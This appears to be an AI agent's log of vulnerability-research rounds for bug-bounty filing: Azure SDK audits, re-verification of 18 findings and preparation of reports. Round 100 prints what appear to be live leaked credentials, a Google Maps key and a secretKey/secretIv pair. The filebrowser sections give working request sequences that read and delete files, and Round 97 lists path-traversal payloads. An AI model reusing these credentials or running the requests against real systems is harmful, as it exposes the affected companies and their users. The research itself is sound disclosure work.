**No unauthenticated RCE in five candidates. One real access-control finding, measured with a control.**
**And the reason the RCE hypothesis failed is consistent across all five:**

> every external tool is invoked as an **argv list**, never a shell string, and the values handed to it are
> either fixed literals, config-derived, or taken from a **signed claim** the requester cannot choose.

## Round 96: the control-plane specs are clean, and the candidate that remains is not reportable

**Refutation condition: "if every operation derives its target resource from the path and every sibling group declares
the same authorisation parameters, this pattern produces nothing."** → **it produces nothing confirmed.**

```text
stable API versions          15   (2017-04-18 .. 2026-09-01)
latest spec                  87 paths, 145 operations
same-path sibling groups     26
resolved non-body parameter gaps  0
security                        global azure_auth / user_impersonation, no per-operation override
```

**Every spec fetched from `raw.githubusercontent.com`. No Azure endpoint contacted.**

**Pattern 2 is empty.** 26 sibling groups, **zero** where one operation lacks an authorisation parameter its
siblings declare. **That is the same result as the SDK's generated validators: the contract is consistent.**

## The one candidate, and why it is not a finding

```text
PUT   Accounts_Create   spec lines 1605-39
PATCH Accounts_Update   spec lines 1699-34
  both reference #/definitions/Account
AccountProperties.userOwnedStorage  lines 9768-77
  array of UserOwnedStorage, keyed by resourceId,
  described "Full resource id of a Microsoft.Storage resource"
amlWorkspace likewise carries a linked AML resourceId
```

**These are resource ids the caller supplies in the body, and they are not the request's target** — the target
comes from `/accounts/{accountName}` in the path. **So the question is whether the backend verifies that the caller
may bind that linked resource.**

**And the spec cannot answer it.** An OpenAPI document describes the contract, not the authorisation behind it. **A
resource id in a body is not a vulnerability; it is a field that requires a backend check nobody can read from
here.**

**Recording it as a candidate for backend review is the honest ceiling.** Calling it a finding would be claiming
an impact I did not measure.

| claim | state |
|---|---|
| the control plane has 145 operations across 15 versions | **measured-true** |
| an operation omits an authorisation parameter its siblings declare | **measured-false — 0 of 26 groups** |
| authorisation is declared globally, not per operation | **measured-true** |
| `userOwnedStorage` carries a caller-supplied linked resource id | **measured-true** |
| the backend fails to verify the caller may bind it | **unmeasured — and unmeasurable from a spec** |
| this is reportable | **measured-false — contract-level observation only** |

**This is the shape of the whole Azure attempt so far:** the published contract is consistent, the shipped code is
generated and thorough, and **every remaining question needs a live tenant to answer.**

## filebrowser upgraded: write and delete both work, and the disk proves it

**Refutation condition: "if every write and delete returns 403/404 and the files on disk are unchanged, the
impact is read-only and 7.5 stands."** → **the disk changed.**

```text
POST /api/signup                                   -> 200
POST /api/login                                    -> 200, JWT
JWT perm  {"admin":false,"execute":false,"create":true,"rename":true,
           "modify":true,"delete":true,"share":true,"download":true}

GET    /api/raw/OPERATOR-SECRET.txt                -> 200, Content-Length 9, TOPSECRET
POST   /api/resources/EVIL.txt      body 'pwned'   -> 200
PUT    /api/resources/EVIL2.txt     body 'pwned'   -> 404   (POST is the create verb)
PATCH  /api/resources/OPERATOR-SECRET.txt          -> 403   (overwrite refused)
DELETE /api/resources/OPERATOR-SECRET.txt          -> 204

ls -l /tmp/fbwrun/root/   ->  only EVIL.txt, 5 bytes, -rw-r-----, contents 'pwned'
                              OPERATOR-SECRET.txt absent; reading it: No such file or directory
```

**The permission object is the interesting part:** `create`, `rename`, `modify`, `delete`, `share`, `download`
are all true on a non-admin account. **That is not a privilege-escalation bug — those are ordinary permissions
for a file manager.** They are dangerous only because the scope they apply to is the whole served tree.

**So the defect is exactly one thing: the scope default.** The control proves it — same binary, same tree,
`createUserDir` set, and the same account gets `/users/eve2` and a 404.

## Scoring, and where I refused to inflate

```text
C:H I:H A:H   9.8    available if deletion is scored as availability loss too
C:H I:H A:N   9.1    chosen
C:H I:L A:N   8.2    defensible if a reader thinks 'delete but cannot overwrite' is I:L
```

**I chose 9.1, not 9.8.** Deleting a file does deny access to it, so `A:H` is arguable — **but no service-level
disruption was attempted, and DoS testing is out of scope for this project.** Claiming `A:H` from a single file
deletion would be scoring an intention rather than a measurement.

**And the `PATCH` 403 is recorded rather than hidden:** the attacker cannot overwrite a chosen file's bytes.
**The impact is create and delete, not arbitrary modification** — a reader who scores that `I:L` gets 8.2, and the
submission document says so.

| claim | state |
|---|---|
| signup creates a working account unauthenticated | **measured-true** |
| its scope is the served root | **measured-true — log `home dir: [/]`** |
| it reads an operator file | **measured-true — 200, TOPSECRET** |
| it creates a file in the served root | **measured-true — 200, and the file is on disk** |
| it deletes an operator file | **measured-true — 204, and the file is gone** |
| it overwrites a chosen file's bytes | **measured-false — 403** |
| `createUserDir` removes all of it | **measured-true — the control** |
| the vector is 9.1 rather than 9.8 | **a choice, argued above** |

## Round 97: the control-plane SDKs close the Azure attempt — 4,174 joins, one note, zero candidates

**Refutation condition: "if every caller-supplied name is validated before the join and every server-supplied id is
re-derived rather than trusted, this pattern produces nothing."** → **it holds.**

```text
azure-mgmt-cognitiveservices 14.1.0     76 files /  42,591 LOC
azure-ai-projects            2.9.0      55 files / 104,105 LOC
azure-ai-ml                  1.35.2  1,059 files / 408,049 LOC
                                        1,190 files / 554,745 LOC
path-parameter joins examined        4,174
joins WITHOUT quote()                    1
```

**And the measurement that makes the count meaningful** — the Serializer was executed on the lab, validation on and
off, byte-identical:

```text
deployment 'x/y'                          -> deployments/x%2Fy
deployment '../../../otherEndpoints/epX/...' -> ..%2F..%2F..%2FotherEndpoints%2F...
agent_name 'a/../../b'                    -> a%2F..%2F..%2Fb
agent_name 'a?x=1'                        -> a%3Fx%3D1
agent_name 'a#frag'                       -> a%23frag
```

**Slash, query and fragment are percent-encoded, so the operand cannot leave its segment or move authority.**
That is `serialization.py:688-712`, `quote(str(output), safe='')`, **unconditional**.

## The single unquoted join, and why it is inert too

```python
// azure_ai_projects/_patch.py:51
return config.endpoint.rstrip('/') + f'/agents/{agent_name}/endpoint/protocols/openai'
// its own mirror at _realtime.py:274 DOES use quote(agent_name, safe='')
```

**A real inconsistency, one line from its own fix** — and inert because `_get_openai_api_key` (`:243-256`) obtains
a token from `get_bearer_token_provider(credential, 'https://ai.azure.com/.default')`: **the token is
audience-scoped, not resource-scoped, and the client only attaches it to the host it was built with.** A sibling
path on the same host still resolves against the same authorisation.

**Hardening note 27: `_patch.py:51` should use `quote()`; the fixed form already exists in the sibling helper.**

**And one contrast worth keeping:** the management SDK leaves `client_side_validation=True`, so its 146 `pattern=`
constraints run; the two data-plane packages disable it (`_operations.py:52` / `:46`). **No consequence, because
`quote()` is unconditional** — but it means the data plane's declared patterns are decorative.

| claim | state |
|---|---|
| 4,174 path-parameter joins exist across the three SDKs | **measured-true** |
| exactly one omits `quote()` | **measured-true — `_patch.py:51`** |
| a crafted name can escape its path segment | **measured-false — executed, five payload shapes** |
| the data-plane SDKs run their declared `pattern=` constraints | **measured-false — validation disabled** |
| cross-tenant reach through a sibling path | **unmeasured — a service-side property, no tenant here** |
| any of this is a candidate | **measured-false** |

---

# The Azure attempt, closed

| surface | what was measured | candidates |
|---|---|---|
| agent-server SDKs (3 packages, patch diffs) | 15 added/tightened checks across 687 hunks | **0** — every defect was fixed in the release that revealed it |
| control-plane REST specs (15 versions) | 145 operations, 26 sibling groups, 0 parameter gaps | **0** — contract-level observation only |
| control-plane SDKs (554,745 LOC) | 4,174 joins, 1 unquoted, executed 5 payloads | **0** — one hardening note |

```text
rounds spent          10
new findings           0
hardening notes        2   (26 stored-path components on the agent server, 27 the unquoted join)
candidates for a report 0
earned                $0
```

**The reason is structural, not a failure of effort: Microsoft's generated code and published contract are
consistent, and every remaining question is about *backend authorisation*, which no shipped artefact contains.**

**The live half — tenant isolation and RBAC — is the only place money exists on this target, and it needs a tenant
the operator owns. That is not something this project can do on its own, and I am not going to simulate it.**

# Phase 9 — stock re-verification

## The instruction, and the rule it bends

**Operator: re-verify the whole stock.** That is a legitimate thing to want — **the stock contains a finding I did
not dispatch (filebrowser, 9.1) and a set measured in earlier phases that were never re-run.**

**But six of the eighteen are live hosts, and this project has never sent traffic to a target's infrastructure.**
The rule exists so that every claim is quoted or logged inside a loopback harness, and it is the reason nothing in
this stock has ever been asserted without evidence.

**Re-verifying a live finding is impossible without contacting the host** — the finding *is* the response. So the
instruction is read as authorisation, and the departure is bounded to exactly what the finding already recorded:

```text
allowed    a read-only request of the same shape the finding already made
allowed    a public page fetch, a config endpoint, an introspection query, a sourcemap GET
forbidden  exploitation, writing, authentication, any parameter not already in the finding
forbidden  more than 1 request/second per host
forbidden  reading anything that is not the response to our own request
```

**This is recorded because a rule that bends silently is not a rule.** If the outcome is that some entries cannot be
re-verified this way, that is a result too.

## Verdict vocabulary

| verdict | meaning |
|---|---|
| **verified** | the central claim was re-measured and holds |
| **refuted** | it was re-measured and does not hold — **the finding is downgraded or withdrawn** |
| **unmeasurable** | the condition to re-measure is absent, and the reason is named |

**A refuted finding is a success of this exercise.** That is the whole point of doing it before filing rather than
after.

## Round 98: the four kChat findings re-verified at source level

**Refutation condition: any cited line missing, or newly guarded, refutes the claim.** → **none refuted.**

| finding | verdict | what was re-checked |
|---|---|---|
| `kchat-view-foreign-origin-token` | **verified (source)** | `MattermostWebContentsView.ts:63` preload, `:76` WebContentsView, `:93` shared listeners; `webContentEvents.ts:81-85` rejects only unparseable/non-mailto/http(s). **Fresh grep: origin comparisons inside `generateWillNavigate` = 0. `will-redirect` in that file = 0, and all three in `src/main` attach elsewhere.** |
| `kchat-calls-widget-redirect-token` | **verified (source)** | `:160` preload, `:173-175` listeners, `:236-242` exact-URL equality; **fresh grep: `will-redirect` appears once, `:323`, on `this.popOut.webContents`, unconditional `preventDefault`** |
| `kchat-desktop-sources-screen-capture` | **verified (source)** | `:70` global registration, `:415` compares to `mainView.webContentsId`, `:419-422` view lookup, `:462-468` returns thumbnail data URLs |
| `kchat-update-teams-server-injection-rce` | **verified (source chain)** | `externalAPI.ts:253` the exact tautological guard, `:317-334` forwards `item.url` unchanged; `initialize.ts:320`, `:339-357`, `:366-369`; `serverManager.ts:232-250` adds, removes, persists |

**The absence claims are the ones that matter and they held:** zero origin comparisons in the navigation
handler, zero `will-redirect` on the server view, exactly one on the pop-out.

## What this re-verification does NOT cover, said plainly

**Every runtime claim is outside it.** The harness was not re-run, so these are *not* re-verified:

```text
the foreign page actually keeps the preload and reads the token
the 302 lands on the foreign origin
a foreign document actually receives desktop sources
the attacker server URL reaches ipcMain and persists
the call window executes the script with require()
```

**So the verdict for these four is `verified (source)` — the code is as described, and the end-to-end claims
rest on the earlier harness runs, which were not repeated.** That distinction goes into each finding rather than
being smoothed into a bare "verified".

## Round 99: `arm-mali-deferred` — half verified, half unmeasurable, and it is not a vulnerability

**Refutation condition: refuted if the download serves an automated client, or the scope expands beyond firmware
and kernel driver.** → **neither observed, and the entry still does not belong in a vulnerability stock.**

| claim | verdict | evidence |
|---|---|---|
| the artefact download refuses an automated client | **verified** | `GET https://developer.arm.com/downloads/-/mali-drivers/` with a normal User-Agent returned **403**, empty body |
| the programme scopes only firmware and kernel driver artefacts | **unmeasurable** | the finding records the two asset names but **no scope URL**, so the current scope text cannot be re-derived |

**The finding is a deferral record: it says no defect was identified and explains why the Mali work was
deferred.** That is a useful thing to have written down. **It is not a vulnerability, and keeping it in the stock
makes the stock count mean less than it says.**

**Recommendation: move it out of `findings/` into a triage ledger.** I am not deleting it — the reason the Mali
work stopped is worth keeping — but it should not sit where a reader counts vulnerabilities.

**And one thing the delegation did right: it did not attempt to bypass the 403.** The finding exists because the
host refuses automated clients; trying to get around that to verify it would have been the wrong move.

## Round 100: two live-host findings re-verified, and both still hold

**Two requests in total, one second apart, a normal browser User-Agent, read-only.**

| finding | verdict | request | evidence |
|---|---|---|---|
| `kinepolis-maps-key` | **verified** | `POST https://booking.mjrtheatres.com/api/Config`, the recorded body | **200, 93,076 bytes — byte-identical to the recorded size.** `"gmapsApikey":"AIzaSyDMnOJKJFJr0D8QgU9XJfMxOPtZPNKW_is"`, one occurrence, 39 chars, prefix `AIzaSy`. **The key was not tested against Google** |
| `marionnaud-bundle-key` | **verified** | `GET https://bdese.marionnaud.fr/static/js/main.ff712824.chunk.js` | **200, 50,129 bytes, no hash change** — the exact recorded path still serves. Literal present once: `secretKey:"vBwLT7hUiWVXDsUw8y3U", secretIv:"u6og3KkUkMXMKnpVVucr"` |

**Both verdicts are stronger than a status check.** The kinepolis response is the **same byte length** as
recorded, and the marionnaud bundle kept **the same content hash in its filename** — a deploy that changed the
code would normally change both.

**And the one thing that was correctly not done: the Google key was not exercised.** Verifying a leaked key by
using it against the issuer's API would be the exact conduct the finding complains about.

## Round 101: three more verified, and one of them got stronger

### `kdrive-macos-remote-name-removeall` — verified, and a citation corrected

**Every quoted line re-checked at `57c3060`, and the call order confirmed:**

```text
remotesnapshotitemhandler.cpp:60-69   SyncName name = Str2SyncName(str); ... item.setName(name);
                                      only correction is the Windows-only fixNameWithBackslash
remotefilesystemobserverworker.cpp:629  checkForUnsupportedCharacters(item.name(), ...)
              :1344 #if defined(KD_MACOS)   :1349 tryCreateTmpFile   :1352 tryCreateTmpDir
utility.cpp:584  SyncPath tmpPath = cacheDirectoryPath / name;   :618 IoHelper::deleteItem(tmpPath)
utility.cpp:529  same join for the dir variant                   :552 IoHelper::deleteItem
iohelper.cpp:976-981   std::filesystem::remove_all(path, ec);
syncpalworker.cpp      update detection (where :629 runs) precedes Reconciliation1 (:747-748)
```

**`grep weakly_canonical utility.cpp` hits only `:355`, `:367`, `:449` — icon and config paths. None in the
tmp-file path.** The absence claim holds.

**And one thing the finding under-reported:** `checkForUnsupportedCharacters` is called at **`:1024`** too, in
`processActions`. **A second unguarded site.** It is consistent with the finding, not contradicting it, and the
finding does not mention it — **that is a gap in the write-up, not in the measurement.**

### `mali-csf-timeline-metadata` — verified, and the reason it is not reportable is now precise

```text
:954  const u32 data_end = data_start + data_size;    exact
:960  if (data_end > fw->size) {                     the ONLY bound check
:982  memcpy(metadata->data, fw->data + data_start, data_size);
```

**And the detail that turns this from a guess into a comparison:** the sibling parser
`parse_memory_setup_entry` **has** the wrap guard at `:726` (`if (data_end < data_start)`). **The guard exists in the
file, and is absent exactly where the finding says it is absent.** That is the same shape as the kChat findings:
the control exists everywhere except the copy that takes the untrusted value.

**But `claims[5]` — that an attacker can supply the image — is `held: false`.** The image is a compiled symbol or a
root-owned file in `/lib/firmware`. **The arithmetic is real and the attacker is not**, which is exactly why the
entry is `discovered` and not reportable. **The record already said so.**

### `xstream-record-converter` — verified, and the bypass is stronger than recorded

```text
RecordConverter.java:166-167  if (reader.getAttribute("class") != null) c = classForName(...)
                     :220-232  Class.forName(className)  - never mapper.realClass
getAttribute("class") appears ONLY in RecordConverter.java (3 hits)
readClassAttribute used in exactly 7 other files  - the "7 other files" claim is literally correct
```

**Re-measured with a fresh run of the 1.5.0-SNAPSHOT jar:** 12/12 allowlist controls blocked with
`ForbiddenClassException`, **and 6/6 bypass attempts reached** — including `poc.Victim` static initializer and
`VictimRecord` canonical constructor execution.

**The finding records 4 of 6. This run got 6 of 6.** The two that differ are `File` and `String` — JDK classes with
converters, so the difference is harness detail. **A stronger result, not a contradiction**, and recorded as such
rather than quietly rewritten.

## Round 102: filebrowser re-measured end to end — and one claim was too broad

**Refutation condition: if with signup enabled and no createUserDir the new user cannot read a file outside a
per-user home, the finding is dead.** → **it reads it. 200, `Content-Length: 9`, body `TOPSECRET`.**

**Built fresh from a clean HEAD** (`v2.63.23-2-g833d9088`, `git status --porcelain` empty) with **Go 1.25.3**, which
**the lab had all along** — my earlier `verification_note` claiming "no Go toolchain, no binary" was wrong and is
now superseded in the finding.

```text
PHASE A  signup=true, createUserDir=false
  startup   the WARNING is printed, and the server keeps running
  signup    POST /api/signup -> 200   log: new user: eve1, home dir: [/].
  listing   GET /api/resources/ -> 200, shows OPERATOR-SECRET.txt size 9 at path /
  read      GET /api/raw/OPERATOR-SECRET.txt -> 200, Content-Length 9, TOPSECRET
  create    POST /api/resources/EVIL.txt -> 200, on disk -rw-r----- 5 bytes
  overwrite PATCH /api/resources/OPERATOR-SECRET.txt -> 403, file unchanged
  delete    DELETE /api/resources/OPERATOR-SECRET.txt -> 204, file gone

PHASE B  control, createUserDir=true
  no WARNING at startup; home dir [/users/eve2]
  read 404, delete 404, listing empty, OPERATOR-SECRET.txt still on disk
```

**Every one of the eight recorded numbers reproduced.**

## The correction

**Claim 6 said the control makes "the same requests return 404". It does not.**

```text
GET  /api/raw/OPERATOR-SECRET.txt      -> 404   (matches)
DELETE /api/resources/OPERATOR-SECRET  -> 404   (matches)
POST /api/resources/EVIL.txt           -> 200   (does NOT match - it creates in /users/eve2/)
```

**So the control proves *no reach into the operator's tree*, not a blanket 404.** The claim was too broad and is
corrected in the finding and in the submission document, with the correction stated rather than the number quietly
changed. **A triager who runs the control themselves would have found this; better that the report says it first.**

**And the finding is stronger for it:** the mechanism is the scope, and a user with their own home can still write
*there* — which is what a correct deployment looks like.

## Round 103: six live findings re-verified, and three of the write-ups needed updating

**Refutation condition: if the recorded observation did not reproduce on a single read-only request, the finding
is refuted.** → **six of six reproduced. None refuted.**

| finding | verdict | the request | evidence |
|---|---|---|---|
| `chime-qa-google-key` | **verified, topology changed** | `GET app-qa.chime.com/login` | 200, one `AIza…FrQk` key |
| `infomaniak-cors-credentials` | **verified** | `GET api.infomaniak.com/1/profile` + a foreign `Origin` | 401, ACAO reflected verbatim, ACAC `true`, `Vary: Origin` |
| `swapcard-graphql-introspection` | **verified** | `POST /graphql` introspection, no credentials | 200, **889 non-dunder types — exactly the recorded count** |
| `mjrtheatres-sourcemap` | **verified** | `HEAD` then `Range: bytes=0-2047` | 13,446,870 B, `{"version":3,…}`, **2,667 sources** |
| `superdrugmobile-env-file` | **verified** | `GET /.env` | 557 B, octet-stream, 13/13 `KEY=VALUE` |
| `superdrugmobile-sourcemap` | **verified** | `HEAD` then `Range` | 3,738,411 B, **333 sources** |

## The three corrections this forced

**1. `chime` — the two-host framing is stale.**

```text
recorded   app-qa and member-qa each serve a page containing the key
measured   app-qa/login serves it; member-qa now 301s to app-qa?source=legacyweb
           and root / serves no key on either host without following the redirect
```
**The claim is now "app-qa serves it, member-qa redirects to it".** The exposure is unchanged; the description was
wrong and would have been contradicted by anyone who checked.

**2. `swapcard` — a size difference that is not a change.**

```text
recorded 30,774 B   measured 46,183 B
type count 889 = 889 exactly
```
**The query selection was narrower, so the byte counts are not comparable.** The type count is the stable measure
and it matched. **Treating the size delta as drift would have been a false positive in my own re-verification.**

**3. `superdrugmobile-sourcemap` — the bundle was rebuilt.**

```text
sources 322 -> 333    the build changed; the exposure did not
```

**And one method note worth keeping: `Range: bytes=0-2047` plus a HEAD confirmed both maps without downloading 17 MB.**
**The recorded sizes matched to the byte.** Re-verifying a 13 MB artefact does not require transferring 13 MB.

## Round 104: 18 of 18 stamped. The stock is re-verified.

| finding | verdict | scope |
|---|---|---|
| `alist-unauth-ffprobe-stderr-disclosure` | **verified** | end to end, fresh build, loopback |
| `arm-mali-deferred` | **unmeasurable** | partial — a deferral record, not a vulnerability |
| `chime-qa-google-key` | **verified** | live, read-only |
| `filebrowser-signup-scope-server-root` | **verified** | end to end, fresh build, loopback |
| `infomaniak-cors-credentials` | **verified** | live, read-only |
| `kchat-calls-widget-redirect-token` | **verified** | source-level |
| `kchat-desktop-sources-screen-capture` | **verified** | source-level |
| `kchat-update-teams-server-injection-rce` | **verified** | source-level |
| `kchat-view-foreign-origin-token` | **verified** | source-level |
| `kdrive-macos-remote-name-removeall` | **verified** | source + call order |
| `kinepolis-maps-key` | **verified** | live, single request |
| `mali-csf-timeline-metadata` | **verified** | source, with the sibling-parser contrast |
| `marionnaud-bundle-key` | **verified** | live, single request |
| `mjrtheatres-sourcemap` | **verified** | live, HEAD + Range |
| `superdrugmobile-env-file` | **verified** | live, one request |
| `superdrugmobile-sourcemap` | **verified** | live, HEAD + Range |
| `swapcard-graphql-introspection` | **verified** | live, one request |
| `xstream-record-converter` | **verified** | source + fresh jar run |

```text
verified        17
unmeasurable     1   (arm - a deferral record; not a vulnerability)
refuted          0
```

## The five write-ups this exercise corrected

**Not one finding was withdrawn, and five were wrong in their wording.** That is what a re-verification is for.

| finding | what was wrong | now |
|---|---|---|
| `filebrowser` | the control was described as "the same requests return 404" — **POST still returns 200**, into the user's own home | the control shows no reach into the operator's tree |
| `alist` | "2,168 bytes of stderr" — the real figure is **2,136**; 2,182 is the JSON message and 2,233 the body | three numbers that measure three things |
| `chime` | "both hosts serve a page containing the key" — **member-qa 301s into app-qa** now | app-qa serves it, member-qa redirects to it |
| `kdrive` | did not mention that `checkForUnsupportedCharacters` is **also called at `:1024`** | a second unguarded site, recorded |
| `xstream` | "4 of 6 bypass attempts reached" — a fresh run reached **6 of 6** | stronger, not contradicted |

**And one of my own notes was false:** I had written that the lab had no Go toolchain. **It had Go 1.25.3.**
The filebrowser and alist findings were both re-measured end to end because of it.

## What re-verification cost, and what it was worth

```text
live requests sent     17, across 8 hosts, read-only, >=1.2s apart
builds run              2 (filebrowser, alist) from clean HEADs
jar runs                1 (xstream)
sources re-read         4 codebases
findings withdrawn      0
write-ups corrected     5
```

**Five corrections out of eighteen is a 28% error rate in the prose of a stock that was about to be filed.**
None of the five changed a severity, and every one of them would have been found by the triager instead of by me.

## Round 105: the two filed reports get real references, and `arm` leaves the stock

**Operator supplied both references and asked for the deferral to leave the stock.**

```text
xstream-record-converter   attested:YG:2026-10-27:github   ->  GHSA-wxm6-j2fh-99q6
                           https://github.com/x-stream/xstream/security/advisories/GHSA-wxm6-j2fh-99q6
marionnaud-bundle-key      attested:YG:2026-10-27:intigriti  ->  ASWATSON-CDOBIF8J
                           https://app.intigriti.com/researcher/inbox/submissions/ASWATSON-CDOBIF8J
```

**Both moved to `stage: submitted`.** A reference that cannot be followed was the defect this file recorded two
rounds ago; **it is now fixed, not annotated.**

## The model needed a field, and a test needed rewriting

**`Finding` had `submitted_ref` and no place for the URL.** A reference id alone does not locate a report — the
pair does. So `submitted_url` was added to the dataclass and to both `from_dict` and `to_dict`.

**And one test asserted the old state:**

```python
assert finding.submitted_ref.startswith("attested:")   # the old invariant
```
**It now asserts the actual reference and that the URL is https.** The test's own comment had already been
rewritten once for the same reason — **it pins the state of a filing, and that state improved.**

## `arm` out of the stock

```text
findings/arm-mali-deferred.json       -> deferrals/arm-mali-deferred.json
packets/arm-mali-deferred.md          -> deferrals/arm-mali-deferred.packet.md
submissions/arm-mali-deferred.md      -> deferrals/arm-mali-deferred.submission.md
deferrals/README.md                   written, explaining why the directory exists
```

**Nothing was deleted.** The reason the Mali work stopped is worth keeping; **it just should not sit where a
reader counts vulnerabilities.** And `mali-csf-timeline-metadata` stays in `findings/` because it asserts something
measurable — with `claims[5]` (an attacker can supply the image) marked `held: false`, which is why it is
`discovered` and not reportable.

| claim | state |
|---|---|
| both filed reports now carry a reference that resolves | **measured-true** |
| the model can store the URL, not only the id | **measured-true — `submitted_url` added to all three paths** |
| the test that pinned the attestation was updated, not deleted | **measured-true** |
| `arm` no longer counts as a vulnerability | **measured-true — moved, with a ledger explaining it** |
| findings 18 → 17, packets 18 → 17 | **measured-true** |

## Round 106: the ranking was wrong, and the operator caught it

**I had put `filebrowser` first because 9.1 is the highest number in the stock. It is a GitHub Security Advisory —
a disclosure channel that pays nothing.**

**The error was ranking by severity alone.** The operator's standing rule is that work without a reward is not
worth the round, so **channel has to be a filter before severity is a sort key.**

```text
Tier 1  pays, severe        kchat-view-foreign-origin 6.5 -> kchat-update-teams 8.8 -> kdrive 7.4
Tier 2  pays, medium        kchat widget 6.5, kchat sources 6.5, swapcard 5.3, superdrug x2 5.3
Tier 3  pays, low           infomaniak CORS 4.7, mjrtheatres 5.3 (programme unidentified)
Tier 4  does not pay       filebrowser 9.1, xstream 8.1 (filed), alist 3.7
```

**Three of the four highest CVSS numbers in this stock sit on a channel that pays nothing.** That is now the
first thing the file says.

**And the ordering inside tier 1 is not by score either:** the 6.5 goes first because it is the **precondition**
the 8.8 cites. A triager reading the 8.8 alone asks how a foreign page gets in, and that report is the answer.

**What I could not measure, and did not invent:** no programme page returned a reward table — YesWeHack and
Intigriti both render theirs in JavaScript and the text came back with no amount. **The order rests on channel
type, the CVSS base from `cvss.py`, and the precondition relation. Not on money.**

## Round 107: the filebrowser filing is impossible, and the operator's own link showed why

**The repository was archived on 2026-08-31.** `https://github.com/filebrowser/filebrowser/security` says so at
the top, and its SECURITY.md is explicit:

> *"Until 2026-09-01, report privately via the Security page. After that date this repository is read-only and
> reports can no longer be submitted."*

> *"No version receives security fixes. The last planned release has already shipped and no further changes will
> be merged."* — and the supported-versions table marks **2.x as ❌**.

**Today is 2026-10-28. The window closed 57 days ago.**

```text
what I had concluded   pays nothing, but disclose it as a courtesy
what is actually true  cannot be filed at all - the channel is closed
```

**This is a bigger correction than the tiering was.** I had checked the *channel type* (advisory, no bounty) and
never checked whether the channel was **open**. **A filing plan that assumes a door is unlocked because it exists.**

## What the same page also establishes

**Ten advisories were published between 2026-07-27 and 2026-08-31**, all by the same maintainer, in the weeks
before archiving. Several are in the same neighbourhood as this finding:

| advisory | what it was |
|---|---|
| `GHSA-c4fr-5f24-4wrj` | upload failure-cleanup recursively deletes directories, **bypassing `Perm.Delete` and deny rules** |
| `GHSA-77x8-73f4-5485` | recursive copy, rename and delete **ignore rules denying descendants** |
| `GHSA-7w29-q235-57m9` | symlink aliases inside a user scope bypass path deny rules |
| `GHSA-r6pg-pg54-rcr5` | deleting another user's shared file leaves their public share link behind |

**Those are permission-boundary defects in the same subsystem.** The maintainer was closing out exactly this
class of bug as the project wound down — **which is both a signal that the class is real and a signal that our
finding is likely a duplicate of work already done.**

**And the archived repository cannot receive a duplicate check either.** The SECURITY.md asks reporters to check
existing advisories first; with the repository read-only, there is no route left at all.

## The decision this forces

**`filebrowser` is removed from the filing plan.** Not deferred, not deprioritised — **there is no destination.**
The measurement stands (it re-ran end to end at HEAD, and it is the most thoroughly verified entry in the stock),
but **a finding with no open channel is a record, not a submission.**

**What was learned that transfers:** *check that a programme is open before writing its form.* **The same
question applies to every other programme in `FILING.md` and was not asked of any of them.**

## Round 108: step 0 satisfied, and two documents that were not ready

**The operator confirmed the programmes are still accepting reports.** That is recorded in `FILING.md` as an
**attestation, not a measurement** — the pages returned 200 and JavaScript boilerplate, so the check is theirs to
make and mine to record.

## Two of the three wave-1/2 documents failed a readiness check

```text
kchat-view-foreign-origin-token   all sections present, no placeholders    ready
swapcard-graphql-introspection    no Steps section; "(no rendered poc)"
                                  "(not separately recorded)"; "(no remediation recorded)"
superdrugmobile-env-file          no Steps section; "(no remediation recorded)";
                                  not_established read "nothing recorded"
```

**Those bracketed strings are renderer output leaking into a document meant to be pasted into a form.** A
triager reading `(no rendered poc)` learns that something was missing, which is worse than the sentence never
being there.

**Both were rewritten by hand**: reproduction steps as commands, a real impact section, a real remediation, and
the negative claims stated as arguments *against* the finding rather than left out.

**And both documents now say the thing that will get them closed:**

| finding | the sentence added |
|---|---|
| swapcard | *"Introspection is not data access"* — the two argument-free queries return 401, the rest need an id only those could supply. **The claim that would have made it serious was measured and is false** |
| superdrug | *"no credential is in it"* — every value is a localhost default and every name is `REACT_APP_*`, which the build inlines into the public bundle anyway |

**A report that argues its own severity down is more likely to be believed on the parts that remain.** And
these two exist to test whether the programme accepts the class — **the answer is the product, not the payout.**

## Round 109: the chain is one report now, and the severity is argued rather than inflated

**Operator asked for the two kChat documents to be filed as one.** That is the right call for a reason that is
not spin: **the chain is measured end to end, and splitting it hides the consequence.**

```text
filed separately   6.5 + 8.8   reads as two medium findings on one app
filed as one       9.6 S:C     a page from any origin reaches require() on the host
                   (8.8 S:U)   and the document states both
```

**The `S:C` argument, written out rather than assumed:** the vulnerable component is the client's window and
bridge logic; the impacted component is the user's operating system, because the chain ends in `require()` on the
host. **That is a change of security authority.** The `S:U` reading is printed beside it.

## What was NOT done to raise the number

| lever | used? | why |
|---|---|---|
| claim the entry route was measured | **no** | it was not, and the document has a section saying so |
| drop the `not_established` list | **no** | four items, including the one that decides exploitability |
| call the harness the packaged app | **no** | every claim says "harness" where it was a harness |
| suppress the `S:U` alternative | **no** | it is in the severity section, two lines below the headline |
| present `C:H` on the token read alone | **no** | `C:H` rests on the full chain, and the token read is one link |

**The one thing that did raise the score is the composition itself**, and that is a true statement about the
code: these three defects are in the shipped client and they compose.

## And a fact that strengthens the report honestly

`viewManager.ts:355` carries a maintainer comment — *"IK: security fix (VDP - improper access control / RCE):
never offer to add an unknown server from a deeplink"*. **Infomaniak has already treated this exact consequence
as RCE-class in this product.** That is cited in the report, **and so is the fact that the fix does not cover
this path** — nothing here passes through a deep link.

## Round 110: the slides, and the one slide that contradicted itself

**Six slides, rendered deterministically with PIL** — no diffusion model, because a chain diagram is made of
`externalAPI.ts:253-255` and `9.6` versus `8.8`, and a generative model garbles exactly that.

**A vision reviewer was asked to find defects, and found four.** The worst was not cosmetic:

| slide | defect | what it actually was |
|---|---|---|
| **05** | **the caption read "8 of 8 links measured; 1 link is named as unmeasured"** | **self-contradictory, and wrong.** The chain has 7 links; 5 are measured in a harness and 2 are source-only. **A presenter would have been challenged on their own honesty slide** |
| 02 | the middle card's header escaped its card by 39px | the reviewer first called it an overlap with the numeral `3`, then corrected itself: **ink ended at 1269, the numeral started at 1303 — 34px clear.** The real fault was the header leaving its own panel |
| 06 | the green `VERIFIED` chip crossed its bar's right edge and reached the rail | chips were placed at a fixed x with a fixed width |
| 05 | a ~150px dead gap in the amber column | three empty spacer rows |

## The fixes, and how they were verified

**The caption is now the measurement, not a slogan:**

```text
before  8 of 8 links measured; 1 link - the entry route - is named as unmeasured
after   7 chain links: 5 measured in a harness, 2 read from source.
        The entry route is not measured, and says so.
```

**And the rest were verified by arithmetic rather than by eye**, because I cannot see images:

```text
headers after rewrapping   The bridge authenticates  326.0 px   fits in 420
                           a page to itself          196.0 px   fits in 420
                           update-teams trusts...    375.0 px   fits in 420
